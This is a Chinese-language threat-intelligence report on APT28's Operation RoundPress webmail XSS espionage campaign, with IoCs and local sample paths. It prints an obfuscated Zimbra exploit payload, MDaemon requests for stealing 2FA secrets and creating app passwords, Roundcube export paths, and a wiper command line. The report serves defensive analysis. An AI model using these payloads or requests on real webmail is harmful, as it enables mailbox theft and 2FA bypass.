# [APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密

* **攻击类型**：APT 国家级网络间谍行动（Webmail 跨站脚本漏洞利用 + 零点击/阅读即触发 JS 窃密与 2FA 绕过 + 协同鱼叉附件投递）
* **活跃时间与地区**：
  * **Operation RoundPress 主行动**：2023 年（至少 2023 年 9 月起）至 2024 年 12 月持续活跃（2025 年 5 月 15 日 ESET 公开披露）；2023 年仅针对 Roundcube，2024 年扩展至 Horde、MDaemon 与 Zimbra。
  * **波及地区与目标**：主要面向与俄乌战争高度相关的东欧目标——乌克兰政府机构（西部地区国防专门检察院、地方政府、军方、民航运输、国防企业、国有交通企业）以及保加利亚、罗马尼亚国防工业与国防通信企业（含向乌克兰供应苏制武器的军工企业）；同时波及希腊、喀麦隆、塞尔维亚国家政府、厄瓜多尔军方及塞浦路斯环境研究学者（南美、非洲、欧盟均录得目标）。
  * **关联俄系实样捕获时间**：`2023-12-17`（Turla）、`2026-01-30`（Sandworm）、`2026-10-20`（APT28）、`2026-11-16`（UNC4057）（来源：`live_malwarebazaar`）。
* **涉事软件与样本**：
  * **归因组织与关联俄系群体**：俄罗斯总参谋部情报总局（GRU）`Sednit`（又称 `APT28`、`Forest Blizzard`、`Fancy Bear`、`Sofacy`，ESET 以中等置信度归因）；另报告提及同批漏洞亦被 `GreenCube`（`UNC3707`）与 `Winter Vivern` 利用；关联样本库涵盖 `Turla`（FSB）、`Sandworm`（GRU 74455 部队）与 `UNC4057`。
  * **受影响 Webmail 软件与漏洞**：`Roundcube`（`CVE-2020-35730`、`CVE-2023-43770`）、`MDaemon Email Server`（零日漏洞 `CVE-2024-11182`，ESET 于 2024 年 11 月 1 日报告，厂商于 2024 年 11 月 14 日在 `24.5.1` 版本修复）、`Zimbra`（`CVE-2024-27443` / `ZBUG-3730`）、`Horde Webmail`（疑似早年已被 Horde 1.0 修复的旧 XSS 漏洞）。
  * **JavaScript 窃密载荷家族**：`SpyPress.HORDE`、`SpyPress.MDAEMON`、`SpyPress.ROUNDCUBE`、`SpyPress.ZIMBRA`。
  * **发信伪装身份与持久化邮箱**：`katecohen1984@portugalmail[.]pt`（2023-09-29 Roundcube 攻击发件人）、`kyivinfo24@ukr[.]net`（2024-09-11 乌方目标发件人）、`office@terembg[.]com`（2024-11-08 保方目标发件人）；Roundcube Sieve 规则转发收件箱 `srezoska@skiff[.]com`。
  * **SpyPress C2 基础设施（IP / 域名 / 托管商 / 首次发现）**：
    * `91.237.124[.]164` / `jiaw[.]shop`（HOSTGNOME LTD，2023-09-28）
    * `77.243.181[.]238` / `global-world-news[.]net`（2023 年行动关联域名，配置特征与早期 `CVE-2023-23397` 基础设施 `45.138.87[.]250` / `ceriossl[.]info` 一致）
    * `185.225.69[.]223` / `sqj[.]fr`（23VNet Kft.，2024-06-01）
    * `185.195.237[.]106` / `hfuu[.]de`（Network engineer，2024-06-03）
    * `91.237.124[.]153` / `raxia[.]top`（Damien Cutler，2024-06-03）
    * `193.29.104[.]152` / `tgh24[.]xyz`、`tuo[.]world`（GLOBALAXS NOC PARIS，2024-06-04）
    * `146.70.125[.]79` / `rnl[.]world`（GLOBALAXS NOC PARIS，2024-06-07）
    * `45.137.222[.]24` / `lsjb[.]digital`（Belcloud Administration，2024-07-03）
    * `89.44.9[.]74` / `hijx[.]xyz`（M247 Europe SRL，2024-07-05）
    * `111.90.151[.]167` / `ikses[.]net`（Shinjiru Technology Sdn Bhd，2024-12-01）
  * **高危权限与劫持机制**：Webmail 浏览器同源上下文脚本执行、隐藏表单自动填充劫持、强制注销重登诱导、MDaemon 2FA 密钥读取与免 2FA 应用专用密码（App Password）生成、Roundcube 全局 `rcmail.env.request_token` CSRF 令牌窃取与持久 Sieve 邮件转发规则写入。
  * **报告 IoCs（SHA-1）**：
    * `41FE2EFB38E0C7DD10E6009A68BD26687D6DBF4C`（`JS/Agent.RSO`，`SpyPress.ZIMBRA`）
    * `60D592765B0F4E08078D42B2F3DE4F5767F88773`（`JS/Exploit.Agent.NSH`，`CVE-2023-43770` 利用）
    * `1078C587FE2B246D618AF74D157F941078477579`（`JS/Exploit.Agent.NSH`，`SpyPress.ROUNDCUBE`）
    * `8EBBBC9EB54E216EFFB437A28B9F2C7C9DA3A0FA`（`HTML/Phishing.Agent.GNZ`，`CVE-2024-11182` 利用）
    * `F95F26F1C097D4CA38304ECC692DBAC7424A5E8D`（`HTML/Phishing.Agent.GNZ`，`SpyPress.MDAEMON`）
    * `2664593E2F5DCFDA9AAA1A2DF7C4CE7EEB1EDBB6`（`JS/Agent.SJU`，疑似 Horde XSS 利用）
    * `B6C340549700470C651031865C2772D3A4C81310`（`JS/Agent.SJU`，`SpyPress.HORDE`）
    * `65A8D221B9ECED76B9C17A3E1992DF9B085CECD7`（`HTML/Phishing.Gen`，`SpyPress.ROUNDCUBE`）
    * `6EF845938F064DE39F4BF6450119A0CDBB61378C`（利用 `CVE-2023-43770` 的邮件，VirusTotal）
    * `8E6C07F38EF920B5154FD081BA252B9295E8184D`（`JS/Agent.RSP`，`SpyPress.ROUNDCUBE`）
    * `AD3C590D1C0963D62702445E8108DB025EEBEC70`（`JS/Agent.RSN`，`SpyPress.ZIMBRA`）
    * `EBF794E421BE60C9532091EB432C1977517DB1E5` / `EBF794E421BE60C9532091EB432C1977517D1BE5`（`JS/Agent.RTD`，`SpyPress.ROUNDCUBE`）
    * `F81DE9584F0BF3E55C6CF1B465F00B2671DAA230`（`JS/Agent.RWO`，`SpyPress.ROUNDCUBE`）
    * `A5948E1E45D50A8DB063D7DFA5B6F6E249F61652`（`JS/Exploit.Agent.NSG`，`CVE-2023-43770` 利用）
  * **关联本地实样与样本总库路径**：
    * `APT28` 宏文档 `design.docm`（42,001 B，SHA-256 `a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT28-GRU-MacroFormExfil_a3b44405112e_a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT28-GRU-MacroFormExfil_a3b44405112e6364.docm`。
    * `UNC4057` 政策简报 PDF `Euro50_Compact_Concept_Note_Revised_2026.pdf`（519,279 B，SHA-256 `30f70aff08c856d470933a9d1f0d8387723ebd7141c0131e85808ba22ed7e633`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/UNC4057_30f70aff08c8_30f70aff08c856d470933a9d1f0d8387723ebd7141c0131e85808ba22ed7e633.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/UNC4057_30f70aff08c856d4.pdf`。
    * `Turla` 伪装 `.docx` OLE2 宏文档（217,088 B，SHA-256 `2299ff9c7e5995333691f3e68373ebbb036aa619acd61cbea6c5210490699bb6`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla-FSB-OLE2Macro_2299ff9c7e59_2299ff9c7e5995333691f3e68373ebbb036aa619acd61cbea6c5210490699bb6.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Turla-FSB-OLE2Macro_2299ff9c7e599533.docx`。
    * `Sandworm` 假补丁擦除脚本 `KB284726.ps1`（2,746 B，SHA-256 `033cb31c081ff4292f82e528f5cb78a503816462daba8cc18a6c4531009602c2`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Sandworm-GRU-KBWiper-PS1_033cb31c081f_033cb31c081ff4292f82e528f5cb78a503816462daba8cc18a6c4531009602c2.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Sandworm-GRU-KBWiper-PS1_033cb31c081ff429.ps1`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：时政热点鱼叉邮件投递（绕过垃圾邮件过滤并诱导阅读正文）

* **行为序列与强迫交互**：
  1. 攻击者面向使用自建开源或商业 Webmail（Roundcube、Horde、MDaemon、Zimbra）的高价值政府与国防人员定制鱼叉式钓鱼邮件，邮件表面完全正常，无明显恶意附件或可疑下载按钮，仅摘录真实主流新闻媒体报道以绕过垃圾邮件网关并吸引收件人点开阅读。
  2. **乌克兰案例（2024 年 9 月 11 日）**：使用邮箱 `kyivinfo24@ukr[.]net` 向乌克兰目标投递邮件，正文嵌入乌克兰知名媒体 *Kyiv Post* 的新闻摘录与原站链接，将 XSS 触发代码藏匿于不可见的 HTML 正文源码中。
  3. **保加利亚案例（2024 年 11 月 8 日）**：使用被控制或伪造的企业邮箱 `office@terembg[.]com` 向保加利亚国防相关目标发送邮件，正文引用保加利亚合法新闻网站 *News.bg* 的文章摘要与链接，掩护隐形恶意 HTML 载荷。
  4. **MDaemon 零日定向打击（2024 年 11 月 1 日）**：向乌克兰两家国有国防公司及一家民航运输公司精准投递携带 `CVE-2024-11182` 零日漏洞利用代码与 `SpyPress.MDAEMON` 的邮件。
  5. **协同俄系诱饵投递（本地关联实样）**：除 Webmail XSS 链外，俄系组织亦在常规鱼叉投递中分别使用看似安全的欧盟宏观政策简报 PDF（`UNC4057` `Euro50_Compact_Concept_Note_Revised_2026.pdf`）、宏文档 `design.docm`（`APT28`）、伪装 `.docx` 扩展名的 OLE2 文档（`Turla`）及伪装微软知识库补丁名义的 `KB284726.ps1`（`Sandworm`）作为初始入口或横向载荷。
* **真实诱骗原话 / 界面文案**：

> **【乌克兰目标鱼叉邮件主题（2024-09-11，`kyivinfo24@ukr[.]net`）】**
> * `"СБУ схопила банкіра, який працював на ворожу воєнну розвідку в Харкові"`（乌克兰语直译：「乌克兰安全局在哈尔科夫逮捕了一名替敌方军事情报部门效力的银行家」）
>
> **【保加利亚目标鱼叉邮件主题（2024-11-08，`office@terembg[.]com`）】**
> * `"Путин се стреми Тръмп да приеме руските условия вдвустранните отношения"`（保加利亚语直译：「普京寻求特朗普在双边关系中接受俄方条件」）

![阶段 1 实景（报告原图）：2024 年 Operation RoundPress 受害国家与行业分布图（涵盖乌克兰、保加利亚、罗马尼亚、希腊、塞尔维亚、塞浦路斯、喀麦隆及厄瓜多尔的政军与国防工业目标）](../assets/report_screenshots/p5_apt/www-eset-com-dd23588607_c1d0321e.png)

---

#### 阶段 2：浏览器打开邮件即无感触发 XSS 注入（零下载、零外链点击）

* **行为序列与强迫交互**：
  1. 受害者在浏览器中登录自己的 Webmail 门户并正常点开阅读上述时政新闻邮件时，无需下载任何附件或点击链接，服务端或前端渲染引擎在解析邮件 HTML/头部字段时即触发 XSS 漏洞，直接将高度混淆的 `SpyPress` JavaScript 代码注入到当前 Webmail 同源页面上下文中执行：
     * **Roundcube（2023–2024）**：2023 年利用 `CVE-2020-35730`，2024 年切换为 `CVE-2023-43770`。由于 `rcube_string_replacer.php` 将超链接外层方括号内的文本直接转义渲染而未过滤 `<` 与 `>`，攻击者直接在邮件文本中嵌入 `<script>...</script>` 即可在邮件打开时原样执行。
     * **MDaemon（2024 年零日 `CVE-2024-11182`）**：利用 MDaemon HTML 解析器缺陷，在 `<p>` 标签的 `title` 属性内插入闭合标签 `</noembed>`，欺骗解析器逃逸属性上下文并直接渲染紧随其后的恶意 `<img>` 元素触发 JS 执行。
     * **Zimbra（`CVE-2024-27443` / `ZBUG-3730`）**：在日历邀请邮件的 `X-Zimbra-Calendar-Intended-For` 邮件头中注入 `<img/alt=''/src='Zimbra-Calendar'/onerror="...">`；Zimbra 未经清洗即将该头写入 `ZmInviteMsgView.js` 的 `cif` 属性，触发 `onerror` 读取正文中隐藏容器 `<div id="a-cashed-skinLayout2" style="display:none">` 内 Base64 编码的恶意 JS 并经 `eval(atob(...))` 执行。
     * **Horde**：尝试通过 `<img src=x onerror="...">` 经 `window.parent.eval` 解码执行 Base64 载荷（ESET 指出 Horde 1.0 起已过滤 `style` 与 `on*` 属性，攻击者可能误投了针对旧版本的无效利用代码）。
  2. 所有 `SpyPress` 载荷均在脚本内采用随机化变量/函数名及加密字符串表混淆，每次投递生成不同哈希；脚本不具备独立本地持久化模块，但只要受害者再次点开该邮件即重新激活。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面弹窗文案（属阅读正文时在后台 DOM 无感触发的脚本注入）。

---

#### 阶段 3：隐藏表单窃密、强制注销重登诱导与持久化潜伏规则植入

* **行为序列与强迫交互**：
  1. **隐形自动填充凭据窃取（全系 `SpyPress` 通用）**：注入的 `SpyPress` 在当前 Webmail DOM 中动态创建两个宽高与透明度均为 `0%`（完全不可见）的 HTML `<input>` 表单字段，故意命名为与目标系统登录框完全一致的字段名——Horde 为 `horde_user` / `horde_pass`，MDaemon 为 `User` / `Password`，Roundcube 为 `_user` / `_pass`，Zimbra 为 `username` / `password`——诱骗浏览器或密码管理器自动填入受害者的账号密码。一旦密码输入框触发 `change` 并失去焦点，即调用 `input_password_on_change` 将凭据经 Base64 编码（格式 `<email> :: px\n\n<username> <password>`）通过 HTTPS POST 外传至硬编码 C2。
  2. **强制注销与伪造重登劫持（`SpyPress.ROUNDCUBE`）**：部分样本会创建一个指向 `https://<webmail_URL>/?_task=logout&_token=<CSRF_token>`（从全局变量 `rcmail.env.request_token` 读取 CSRF 令牌）的隐藏 `<iframe>`，强行将受害者踢出当前登录态，迫使其在原始登录页面重新手工输入账号密码，并在提交按钮绑定回调通过消息类型 `pax-fish` 截获凭据。
  3. **2FA 密钥窃取与免 2FA 应用密码生成（`SpyPress.MDAEMON`）**：利用窃取到的密码向 `WorldClient.dll?Session=<session_ID>&View=Options-Authentication&TwoFactorAuth=Yes&GetSecret=Yes` 发起请求，窃取绑定验证器的 2FA 二维码底层密钥（消息类型 `2fa`）；同时请求 `CreateAppPassword=1s` 直接创建一个无需输入 2FA 验证码即可在第三方邮件客户端收发邮件的「应用专用密码」（消息类型 `create-app`），从而在受害者修改主密码或更换 2FA 后仍维持邮箱访问权限。
  4. **Sieve 静默转发规则持久化（`SpyPress.ROUNDCUBE`）**：部分样本直接利用 Roundcube 原生功能创建恶意 Sieve 邮件过滤规则，将受害者收到的每一封新邮件自动抄送一份至攻击者控制的加密邮箱 `srezoska@skiff[.]com`，实现即便恶意 JS 停止运行仍长期持续的邮件窃听。
* **真实诱骗原话 / 界面文案**：
* **真实诱骗原话 / 界面文案**：原文未披露额外的虚假弹窗文本；强制注销后向受害者呈现的是被 `SpyPress.ROUNDCUBE` 注入回调劫持的 Webmail 原生登录界面，以及在页面不可见区域诱导浏览器密码管理器自动填充的同源伪装表单。

---

#### 阶段 4：联系人、系统配置与历史邮件批量分批窃取外传

* **行为序列与强迫交互**：
  1. **`SpyPress.MDAEMON` 全量数据外传**：请求 `GetLoginHistory=Yes` 窃取登录历史（类型 `ab`），请求 `View=Contacts` 窃取联系人列表及 `.eml` 邮箱地址；随后遍历邮箱文件夹，过滤掉 `calendar`、`notes`、`documents`、`contacts`、`tasks`、`allowed senders`、`blocked senders` 等非目标文件夹，按页抓取邮件列表并逐封请求 `View=Message&Source=Yes` 下载邮件原文，以 `mail-<folder_name>-<email_ID>` 逐封 POST 至 C2（内置已外传邮件清单去重）。
  2. **`SpyPress.ROUNDCUBE` 低噪周期收割**：每隔 `7,200` 秒（2 小时）运行一次收割例程，利用全局 `rcmail.env.mailboxes` 与 `X-Roundcube-Request` CSRF 请求头，抓取 `?_task=addressbook&_source=0&_action=export` 通讯录及 `?_task=settings&_framed=1&_action=about` 版本/插件信息；邮件抓取仅限定于硬编码截止时间（如某样本为 2024 年 10 月 1 日 06:02:03）之后的新邮件，且连续外传超过 `150` 封即主动暂停至下一个 2 小时周期，以控制网络流量噪音规避检测。
  3. **`SpyPress.ZIMBRA` SOAP 接口窃密**：通过 `POST /service/soap/SearchRequest` 窃取联系人列表与全局配置变量 `ZmSetting`，并以 `setInterval` 每 `14,400` 秒（4 小时）触发一次，遍历每个文件夹前 `80` 封邮件并通过 `view=text&id=<email_ID>` 获取邮件源码回传 C2。
  4. **协同俄系实样外传与破坏链（本地归档实样补充）**：
     * `UNC4057` 政策简报 PDF `Euro50_Compact_Concept_Note_Revised_2026.pdf` 通过八进制转义 `/URI` 隐藏钓鱼链接，诱骗欧洲政策研究目标点击文档内链接，携带 35 位受害者专属追踪令牌 `AT=` 访问 `hxxps://swiftoak[.]com/.../freestpewitsatoms[.]php?AT=cbjey723fvbnwl8fgrevhbnwa3dj28f4hkg`。
     * `APT28` 宏文档 `design.docm` 诱导用户启用宏，在后台执行载荷并准备外传；`Turla` 伪装 `.docx` 文档利用 `AutoOpen` 调用 `WScript.Shell`/`WSy.Shell` 执行脚本；`Sandworm` `KB284726.ps1` 则通过内存编译 C# `RandomByteWriter` 随机覆写破坏文件并强制 `shutdown /r /t 0` 重启瘫痪主机。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增界面话术。

---

### 真实样本静态逆向与代码对抗特征

1. **Zimbra `CVE-2024-27443` 邮件头注入载荷与还原逻辑**
   * 嵌入在 `X-Zimbra-Calendar-Intended-For` 邮件头中的混淆利用代码：
```html
Zimbra Calendar<img/alt=''/src='Zimbra-Calendar'/onerror="window[(function(tmz){ghwa='cxe';return '\x65'+decodeURI('%76')+'\x61\x6c'})()](window[(function(jvqka){const kqd=decodeURI('%61')+'\t'+decodeURI('%6F')+'\x62'; oykbg='doix'; return kqd})()](frames[0].document.getElementById('a-cashed-skinLayout2')['\inn\e\r\T\e\xt']))">
```
   * 反混淆后等价执行逻辑（读取正文中 `style="display:none"` 的 `div#a-cashed-skinLayout2` Base64 脚本并 `eval`）：
```javascript
window['eval'](window['atob'](frames[0].document.getElementById('a-cashed-skinLayout2')['innerText']))
```

2. **`SpyPress` 凭据回传编码格式与关键 Webmail API 利用端点**
   * `SpyPress.HORDE` 等家族将隐藏表单捕获的凭据经 Base64 编码后通过 HTTPS POST 回传，明文解码格式示例：
```text
me@victim.org :: px

myusername mypassword
```
   * **MDaemon 关键窃密与持久化请求路径**：
     * 窃取登录历史：`https://<webmail_URL>/WorldClient.dll?Session=<session_ID>&View=Options-Authentication&GetLoginHistory=Yes`
     * 窃取 2FA 密钥：`https://<webmail_URL>/WorldClient.dll?Session=<session_ID>&View=Options-Authentication&TwoFactorAuth=Yes&GetSecret=Yes`
     * 创建免 2FA 应用密码：`https://<webmail_URL>/WorldClient.dll?Session=<session_ID>&View=Options-Authentication&CreateAppPassword=1s`
   * **Roundcube 强制注销与通信录/邮件窃取路径**：
     * 强制注销（利用 `rcmail.env.request_token`）：`https://<webmail_URL>/?_task=logout&_token=<CSRF_token>`
     * 导出通讯录：`https://<webmail_URL>/?_task=addressbook&_source=0&_action=export&&_token=<CSRF_token>`
     * 获取邮件源码：`https://<webmail_URL>/?_task=mail&_mbox=<mailbox>&_uid=<email_ID>&_action=viewsource`

3. **本地关联俄系实样字节级逆向特征**
   * **UNC4057 PDF 八进制 `/URI` 逃逸（`Euro50_Compact_Concept_Note_Revised_2026.pdf`，519,279 B）**：PDF 1.4 文档共 6 页，由 Microsoft Word 2016 生成；其 `/Annot /Subtype /Link` 的 `/URI` 字段采用八进制转义（`\072\057\057` 替代 `://`、`\056` 替代 `.`、`\137` 替代 `_`）逃避明文 URL 提取，规范解码后指向带受害者追踪参数的 `hxxps://swiftoak[.]com/colobus_...e89e/freestpewitsatoms[.]php?AT=cbjey723fvbnwl8fgrevhbnwa3dj28f4hkg`。
   * **Turla 扩展名伪装 OLE2 宏文档（`2299ff9c...docx`，217,088 B）**：文件扩展名为 `.docx`，实测文件头魔数为 OLE2 复合文档 `D0CF11E0A1B11AE1`，静态可检出 `AutoOpen`、`VBE7.DLL` 及混淆 COM 引用 `WScript.Shell` / `WSy.Shell`。
   * **APT28 宏文档（`design.docm`，42,001 B）**：标准 OOXML/ZIP 容器结构（文件头魔数 `50 4B 03 04`，含 24 个 ZIP 条目），内置 `word/vbaProject.bin` 宏工程。
   * **Sandworm 假补丁内联 C# 擦除脚本（`KB284726.ps1`，2,746 B）**：PowerShell 脚本头尾实测内联编译 C# 类 `RandomByteWriter`，其 `WriteRandomBytes` 方法以 32 字节随机块从头覆写目标文件并将文件改名为随机 4 字母后覆写，随后执行自删除并调用 `shutdown /r /t 0` 立即重启系统：
```powershell
Remove-Item -Path "$env:USERPROFILE\KB284726.ps1"; shutdown /r /t 0;
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Operation RoundPress targeting high-value webmail servers - ESET](https://www.eset.com/blog/en/research/operation-roundpress)
* **真实下载样本**：
  * `APT28` `design.docm`（来源池：`live_malwarebazaar` · 首次捕获：`2026-10-20`）
    * 完整 SHA-256：`a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT28-GRU-MacroFormExfil_a3b44405112e_a3b44405112e6364447e5d96630edfabcf81e5ad37d690c3ebc73770d62aeabd.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT28-GRU-MacroFormExfil_a3b44405112e6364.docm`
  * `UNC4057` `Euro50_Compact_Concept_Note_Revised_2026.pdf`（来源池：`live_malwarebazaar` · 首次捕获：`2026-11-16`）
    * 完整 SHA-256：`30f70aff08c856d470933a9d1f0d8387723ebd7141c0131e85808ba22ed7e633`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/UNC4057_30f70aff08c8_30f70aff08c856d470933a9d1f0d8387723ebd7141c0131e85808ba22ed7e633.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/UNC4057_30f70aff08c856d4.pdf`
  * `Turla` 伪装 `.docx` OLE2 宏文档（来源池：`live_malwarebazaar` · 首次捕获：`2023-12-17`）
    * 完整 SHA-256：`2299ff9c7e5995333691f3e68373ebbb036aa619acd61cbea6c5210490699bb6`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla-FSB-OLE2Macro_2299ff9c7e59_2299ff9c7e5995333691f3e68373ebbb036aa619acd61cbea6c5210490699bb6.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Turla-FSB-OLE2Macro_2299ff9c7e599533.docx`
  * `Sandworm` `KB284726.ps1`（来源池：`live_malwarebazaar` · 首次捕获：`2026-01-30`）
    * 完整 SHA-256：`033cb31c081ff4292f82e528f5cb78a503816462daba8cc18a6c4531009602c2`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Sandworm-GRU-KBWiper-PS1_033cb31c081f_033cb31c081ff4292f82e528f5cb78a503816462daba8cc18a6c4531009602c2.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Sandworm-GRU-KBWiper-PS1_033cb31c081ff429.ps1`
